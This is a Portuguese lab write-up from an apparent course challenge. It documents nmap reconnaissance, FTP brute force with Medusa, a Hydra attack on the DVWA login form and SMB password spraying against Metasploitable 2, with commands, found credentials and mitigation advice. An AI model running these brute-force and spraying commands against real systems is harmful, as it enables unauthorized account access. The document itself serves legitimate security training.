# Ataques de Força Bruta com Medusa e Kali Linux

Projeto prático desenvolvido para o desafio de código da DIO, com o objetivo de simular e documentar ataques de força bruta em ambiente controlado, utilizando Kali Linux e a ferramenta Medusa contra alvos intencionalmente vulneráveis (Metasploitable 2 e DVWA).

> ⚠️ Este projeto foi realizado **exclusivamente em ambiente isolado (rede host-only)**, com fins educacionais. As técnicas aqui descritas não devem ser aplicadas contra sistemas sem autorização explícita.

## Sumário

- [Objetivo](#objetivo)
- [Ambiente de testes](#ambiente-de-testes)
- [Reconhecimento](#reconhecimento)
- [Wordlists utilizadas](#wordlists-utilizadas)
- [Ataque 1 — Força bruta em FTP](#ataque-1--força-bruta-em-ftp)
- [Ataque 2 — Automação de tentativas no formulário web (DVWA)](#ataque-2--automação-de-tentativas-no-formulário-web-dvwa)
- [Ataque 3 — Password spraying em SMB com enumeração de usuários](#ataque-3--password-spraying-em-smb-com-enumeração-de-usuários)
- [Validação dos acessos obtidos](#validação-dos-acessos-obtidos)
- [Recomendações de mitigação](#recomendações-de-mitigação)
- [Aprendizados](#aprendizados)
- [Referências](#referências)

## Objetivo

Compreender, na prática, como funcionam ataques de força bruta contra diferentes serviços (FTP, aplicações web e SMB), utilizando o Kali Linux e o Medusa como ferramentas de auditoria em um ambiente de laboratório controlado, além de propor medidas de mitigação para cada cenário.

## Ambiente de testes

| Componente | Função | IP (rede host-only) |
|---|---|---|
| Kali Linux | Máquina atacante | `192.168.56.101` |
| Metasploitable 2 | Alvo (FTP / SMB) | `192.168.56.102` |
| DVWA | Alvo (formulário web, hospedado na própria Metasploitable2) | `192.168.56.102` |

- Virtualizador: VirtualBox
- Modo de rede: Host-only (`vboxnet0`), sem exposição externa
- Nível de segurança do DVWA: `low` (ajustado apenas para fins do exercício)

## Reconhecimento

```bash
nmap -sV -p- 192.168.56.102
```

**Principais portas identificadas:**

| Porta | Serviço | Versão | Uso no projeto |
|---|---|---|---|
| 21/tcp | ftp | vsftpd 2.3.4 | Ataque 1 |
| 80/tcp | http | Apache httpd 2.2.8 | Ataque 2 (hospeda o DVWA) |
| 139/tcp, 445/tcp | netbios-ssn | Samba smbd 3.X - 4.X | Ataque 3 |
| 22/tcp | ssh | OpenSSH 4.7p1 | Identificado, fora do escopo |
| 23/tcp | telnet | Linux telnetd | Identificado, fora do escopo |
| 3306/tcp | mysql | MySQL 5.0.51a | Identificado, fora do escopo |
| 5900/tcp | vnc | VNC (protocol 3.3) | Identificado, fora do escopo |

> O scan completo levou ~407 segundos e identificou mais de 25 portas abertas no total, típicas de uma máquina propositalmente vulnerável. As demais portas (telnet, rsh, vnc, irc, distccd, etc.) foram identificadas mas não exploradas, por estarem fora do escopo dos três cenários propostos no desafio.

![Scan de portas](./images/nmap-scan.png.png)

## Wordlists utilizadas

```bash
# usuários (FTP e DVWA)
echo -e "msfadmin\nadmin\nuser\nroot\nftp" > users.txt

# senhas (FTP e DVWA)
echo -e "msfadmin\n123456\npassword\nadmin\nletmein" > passwords.txt

# usuários (SMB), com base na enumeração feita com enum4linux
echo -e "root\nmsfadmin\nnobody\nservice\nuser" > smb_users.txt
```

> Wordlists propositalmente pequenas, criadas para fins didáticos — em um cenário real, listas como `rockyou.txt` costumam ser usadas.

## Ataque 1 — Força bruta em FTP

```bash
medusa -h 192.168.56.102 -U users.txt -P passwords.txt -M ftp
```

**Resultado:** o Medusa testou 25 combinações (5 usuários x 5 senhas) e encontrou duas contas válidas:

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: ftp Password: msfadmin [SUCCESS]
```

![Resultado Medusa FTP](./images/ftp-login-validado.png.png)

## Ataque 2 — Automação de tentativas no formulário web (DVWA)

Para este cenário, foi utilizado o **Hydra** em vez do Medusa, por lidar de forma mais direta com cookies de sessão em formulários GET — ferramenta alternativa dentro do escopo flexível proposto no desafio.

Com o nível de segurança do DVWA ajustado para **Low** (DVWA Security > Low), foi acessada a página `Brute Force` e extraído o cookie de sessão (`PHPSESSID`) via DevTools do navegador (F12 > Application/Armazenamento > Cookies).

```bash
hydra -l admin -P passwords.txt 192.168.56.102 http-get-form \
  "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:H=Cookie: security=low; PHPSESSID=<sessao_capturada>:F=incorrect"
```

**Explicação dos parâmetros:**
- `-l admin`: usuário fixo (identificado como padrão do DVWA)
- `http-get-form`: a página de login do DVWA usa método GET
- `H=Cookie: ...`: necessário para manter a sessão autenticada com `security=low`, caso contrário o DVWA redireciona para o login
- `F=incorrect`: texto que aparece na página quando a tentativa falha, usado pelo Hydra para diferenciar sucesso de erro

**Resultado:**
```
[80][http-get-form] host: 192.168.56.102   login: admin   password: password
```

![Resultado Hydra DVWA](./images/hydra-dvwa.png.png)

## Ataque 3 — Password spraying em SMB com enumeração de usuários

Enumeração de usuários do sistema:

```bash
enum4linux 192.168.56.102
```

A enumeração retornou uma lista extensa de usuários e grupos locais/de domínio (ex: `root`, `daemon`, `bin`, `sys`, `games`, `mail`, entre outros), a partir da qual foi selecionado um subconjunto de usuários plausíveis para o teste de password spraying.

Password spraying (uma senha comum contra vários usuários, reduzindo o risco de bloqueio de conta em comparação com força bruta tradicional):

```bash
medusa -h 192.168.56.102 -U smb_users.txt -p msfadmin -M smbnt
```

**Resultado:**
```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ – Access Allowed)]
```

> O resultado indica não apenas uma autenticação válida, mas acesso concedido ao compartilhamento administrativo (`ADMIN$`), o que representaria, em um ambiente real, acesso a arquivos sensíveis do sistema.

![Resultado Medusa SMB](./images/medusa-smb.png.png)
![Enumeração de usuários](./images/enum4linux-usuarios.png.png)

## Validação dos acessos obtidos

Para confirmar que as credenciais encontradas pelo Medusa/Hydra realmente eram válidas (e não falsos positivos), cada uma foi testada manualmente:

**FTP:**
```bash
ftp 192.168.56.102
# Usuário: ftp | Senha: msfadmin
# Retorno: 230 Login successful.
```

**DVWA:** login manual na tela `http://192.168.56.102/dvwa/login.php` com `admin` / `password`, acesso confirmado ao painel.

**SMB:**
```bash
smbclient -L 192.168.56.102 -U msfadmin%msfadmin
```
Lista os compartilhamentos disponíveis (`tmp`, `print$`, `IPC$`, `ADMIN$`, entre outros), confirmando o acesso com a credencial encontrada.

![Validação FTP](./images/ftp-login-validado.png.png)

## Recomendações de mitigação

- **FTP**: desabilitar contas padrão/anônimas, usar SFTP/FTPS, bloqueio por tentativas falhas (fail2ban).
- **Aplicações web**: rate limiting, CAPTCHA, bloqueio de conta após N tentativas, MFA, logs de tentativas de login.
- **SMB**: desativar protocolos legados (SMBv1), políticas de senha forte, segmentação de rede, monitoramento de tentativas de autenticação.
- Geral: monitoramento centralizado (SIEM), alertas de múltiplas tentativas de login, política de senhas fortes e únicas, autenticação multifator sempre que possível.

## Aprendizados

Durante este projeto, entendi na prática que um ataque de força bruta nada mais é do que testar várias combinações de usuário e senha de forma automatizada, até encontrar uma que funcione — e que a eficácia desse ataque depende quase inteiramente de quão fracas são as credenciais do alvo, não de alguma sofisticação da ferramenta em si.

Nunca tinha realizado testes dessa forma, achei bem interessante ver o medusa trabalhando, e como se torna fácil a invasão quando tem-se vulnerabilidades e se usa senhas fracas.

## Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Medusa – Documentação](http://foofus.net/goons/jmk/medusa/medusa.html)
- [Nmap – Manual Oficial](https://nmap.org/book/man.html)
